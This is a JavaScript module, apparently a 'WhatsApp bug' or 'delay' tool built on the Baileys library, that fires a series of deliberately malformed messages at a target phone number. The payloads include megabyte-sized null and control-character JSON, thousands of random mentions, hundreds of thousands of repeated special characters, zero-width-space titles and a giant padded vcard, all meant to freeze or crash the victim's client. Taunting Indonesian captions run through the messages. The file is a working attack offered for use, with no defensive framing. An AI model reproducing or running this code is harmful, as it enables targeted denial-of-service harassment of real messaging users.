'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function VnXDelayHarrd(foxspam, target, ptcp = true) {
  try {
    const generateMasifJids = (length) => Array.from({
        length
      }, () =>
      `1${Math.floor(Math.random() * 9000000)}@s.whatsapp.net`
    );

    const mentionedJidBase = ["0@s.whatsapp.net", ...generateMasifJids(1900)];
    const mentionedJidSuperMasif = generateMasifJids(1900 + 1950);
    const largeEmptyJson = "\u0000".repeat(1045000);
    const largeControlCharJson = "\x10".repeat(1045000);

    const VidMessage = generateWAMessageFromContent(target, {
      videoMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
        mimetype: "video/mp4",
        fileLength: "289511",
        seconds: 15,
        caption: "\n",
        height: 640,
        width: 640,
        contextInfo: {
          isSampled: true,
          participant: target,
          mentionedJid: mentionedJidBase,
          remoteJid: "X",
          forwardingScore: 100,
          isForwarded: true,
          quotedMessage: {
            businessMessageForwardInfo: {
              businessOwnerJid: "0@s.whatsapp.net"
            }
          },
        },
      },
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true
    });
    
    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: VidMessage.message
      },
    }, ptcp ? {
      messageId: VidMessage.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: VidMessage.key.id
    });

    const Msg1 = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Kenal MoroseWave Gak Bang??",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "galaxy_message",
              paramsJson: largeEmptyJson,
              version: 3
            },
            contextInfo: {
              mentionedJid: mentionedJidBase
            }
          }
        }
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg1.message
      },
    }, ptcp ? {
      messageId: Msg1.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg1.key.id
    });

    const Msg2 = generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Njir lah Ada Danzvorever",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "galaxy_message",
              paramsJson: largeEmptyJson,
              version: 3
            },
            entryPointConversionSource: "call_permission_request",
          }
        }
      }
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true,
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg2.message
      },
    }, ptcp ? {
      messageId: Msg2.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg2.key.id
    });

    const Msg3 = await generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Kenal MoroseWave Gak Bang??",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "call_permission_request",
              paramsJson: largeControlCharJson,
              version: 3
            },
            entryPointConversionSource: "galaxy_message"
          }
        }
      }
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true,
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg3.message
      },
    }, ptcp ? {
      messageId: Msg3.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg3.key.id
    });

    const payload = generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "Njir lah delay bet",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "address_message",
              paramsJson: largeControlCharJson,
              version: 3
            },
            entryPointConversionSource: "call_permission_request"
          },
        },
      },
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: payload.message
      },
    }, ptcp ? {
      messageId: payload.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: payload.key.id
    });

    const payload2 = generateWAMessageFromContent(target, {
      viewOnceMessage: {
        message: {
          interactiveResponseMessage: {
            body: {
              text: "\n",
              format: "DEFAULT"
            },
            nativeFlowResponseMessage: {
              name: "call_permission_request",
              paramsJson: largeControlCharJson,
              version: 3,
            },
            entryPointConversionSource: "call_permission_message"
          },
        },
      },
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: payload2.message
      },
    }, ptcp ? {
      messageId: payload2.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: payload2.key.id
    });

    const Msg4 = generateWAMessageFromContent(target, {
      stickerMessage: {
        url: "https://mmg.whatsapp.net/o1/v/t62.7118-24/f2/m231/AQPldM8QgftuVmzgwKt77-USZehQJ8_zFGeVTWru4oWl6SGKMCS5uJb3vejKB-KHIapQUxHX9KnejBum47pJSyB-htweyQdZ1sJYGwEkJw?ccb=9-4&oh=01_Q5AaIRPQbEyGwVipmmuwl-69gr_iCDx0MudmsmZLxfG-ouRi&oe=681835F6&_nc_sid=e6ed6c&mms3=true",
        mimetype: "image/webp",
        fileLength: 12260,
        mediaKeyTimestamp: "1743832131",
        contextInfo: {
          mentionedJid: mentionedJidBase,
          quotedMessage: {
            paymentInviteMessage: {
              serviceType: 3,
              expiryTimestamp: Date.now() + 1814400000
            }
          }
        }
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg4.message
      },
    }, ptcp ? {
      messageId: Msg4.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg4.key.id
    });

    const Msg5 = generateWAMessageFromContent(target, {
      extendedTextMessage: {
        text: "ꦾ".repeat(555555),
        contextInfo: {
          participant: target,
          mentionedJid: mentionedJidBase
        }
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg5.message
      },
    }, ptcp ? {
      messageId: Msg5.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg5.key.id
    });

    const Msg6 = generateWAMessageFromContent(target, {
      videoMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/19384532_1057304676322810_128231561544803484_n.enc?ccb=11-4&oh=01_Q5Aa1gHRy3d90Oldva3YRSUpdfcQsWd1mVWpuCXr4zV-3l2n1A&oe=685BEDA9&_nc_sid=5e03e0&mms3=true",
        mimetype: "video/mp4",
        fileLength: "1515940",
        seconds: 14,
        contextInfo: {
          isSampled: true,
          mentionedJid: [target]
        },
        forwardedNewsletterMessageInfo: {
          newsletterJid: "120363321780343299@newsletter",
          serverMessageId: 1,
          newsletterName: "MoroseWave Nich"
        },
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg6.message
      },
    }, ptcp ? {
      messageId: Msg6.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg6.key.id
    });

    const Msg7 = generateWAMessageFromContent(target, {
      audioMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7114-24/30579250_1011830034456290_180179893932468870_n.enc?ccb=11-4&oh=01_Q5Aa1gHANB--B8ZZfjRHjSNbgvr6s4scLwYlWn0pJ7sqko94gg&oe=685888BC&_nc_sid=5e03e0&mms3=true",
        mimetype: "audio/mpeg",
        fileLength: "389948",
        seconds: 24,
        caption: "Danzvorever Is Back",
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg7.message
      },
    }, ptcp ? {
      messageId: Msg7.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg7.key.id
    });

    const Msg8 = generateWAMessageFromContent(target, {
      imageMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7118-24/31077587_1764406024131772_5735878875052198053_n.enc?ccb=11-4&oh=01_Q5AaIRXVKmyUlOP-TSurW69Swlvug7f5fB4Efv4S_C6TtHzk&oe=680EE7A3&_nc_sid=5e03e0&mms3=true",
        mimetype: "image/jpeg",
        caption: "Lu kenapa Dah??",
        fileLength: "19769",
        contextInfo: {
          mentionedJid: mentionedJidSuperMasif,
          isSampled: true,
          participant: target,
          remoteJid: "status@broadcast",
          forwardingScore: 9741,
          isForwarded: true
        }
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: Msg8.message
      },
    }, ptcp ? {
      messageId: Msg8.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: Msg8.key.id
    });

    const ImgMessage = generateWAMessageFromContent(target, {
      imageMessage: {
        url: "https://mmg.whatsapp.net/v/t62.7161-24/13158969_599169879950168_4005798415047356712_n.enc?ccb=11-4&oh=01_Q5AaIXXq-Pnuk1MCiem_V_brVeomyllno4O7jixiKsUdMzWy&oe=68188C29&_nc_sid=5e03e0&mms3=true",
        mimetype: "image/jpeg",
        fileLength: "289511",
        caption: "kasiann lu pasti delay ya???",
        contextInfo: {
          isSampled: true,
          mentionedJid: ["628123456789@s.whatsapp.net"]
        },
        forwardedNewsletterMessageInfo: {
          newsletterJid: "120363321780343299@newsletter",
          serverMessageId: 2,
          newsletterName: "Salken Bang Gw Danzvorever"
        },
        annotations: [{
          embeddedContent: {
            embeddedMusic: {
              musicContentMediaId: "589608164114572",
              songId: "870166291800509",
              author: "Danzvorever",
              title: "This Is MoroseWave",
              artistAttribution: "https://www.instagram.com/_u/tamainfinity_",
              artworkDirectPath: "/v/t62.76458-24/11922545_2992069684280773_7385115562023490801_n.enc?ccb=11-4&oh=01_Q5AaIaShHzFrrQ6H7GzLKLFzY5Go9u85Zk0nGoqgTwkW2ozh&oe=6818647A&_nc_sid=5e03e0",
            }
          },
          embeddedAction: true
        }]
      }
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 12000,
      isForwarded: true
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: ImgMessage.message
      },
    }, {
      messageId: ImgMessage.key.id
    });

    const MsgDocument = generateWAMessageFromContent(target, {
      documentMessage: {
        url: "https://www.google.com/",
        mimetype: "text/plain",
        title: "\u200b".repeat(90000),
        fileLength: "1",
        pageCount: 1,
        mediaKey: "A1B2C3D4E5F6G7H8",
        contextInfo: {
          mentionedJid: mentionedJidSuperMasif,
          forwardingScore: 100000,
        }
      }
    }, {});

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: MsgDocument.message
      },
    }, ptcp ? {
      messageId: MsgDocument.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: MsgDocument.key.id
    });

    const MsgContact = generateWAMessageFromContent(target, {
      contactMessage: {
        displayName: "MoroseWave",
        vcard: `BEGIN:VCARD\nVERSION:3.0\nN:;${"~".repeat(100000)};;;\nFN:DANZVOREVER\nEND:VCARD`,
        contextInfo: {
          mentionedJid: mentionedJidBase,
          remoteJid: "status@broadcast",
          forwardingScore: 999999999,
        }
      }
    }, {
      ephemeralExpiration: 0,
      forwardingScore: 9741,
      isForwarded: true
    });

    await foxspam.relayMessage(target, {
      groupStatusMessageV2: {
        message: MsgContact.message
      },
    }, ptcp ? {
      messageId: MsgContact.key.id,
      participant: {
        jid: target
      }
    } : {
      messageId: MsgContact.key.id
    });

    console.log(`Successfully send delay by @AGGS9`, target);

  } catch (err) {
    console.log(`error saat mengirim bug`, target, err);
  }
}

module.exports = { VnXDelayHarrd: VnXDelayHarrd };
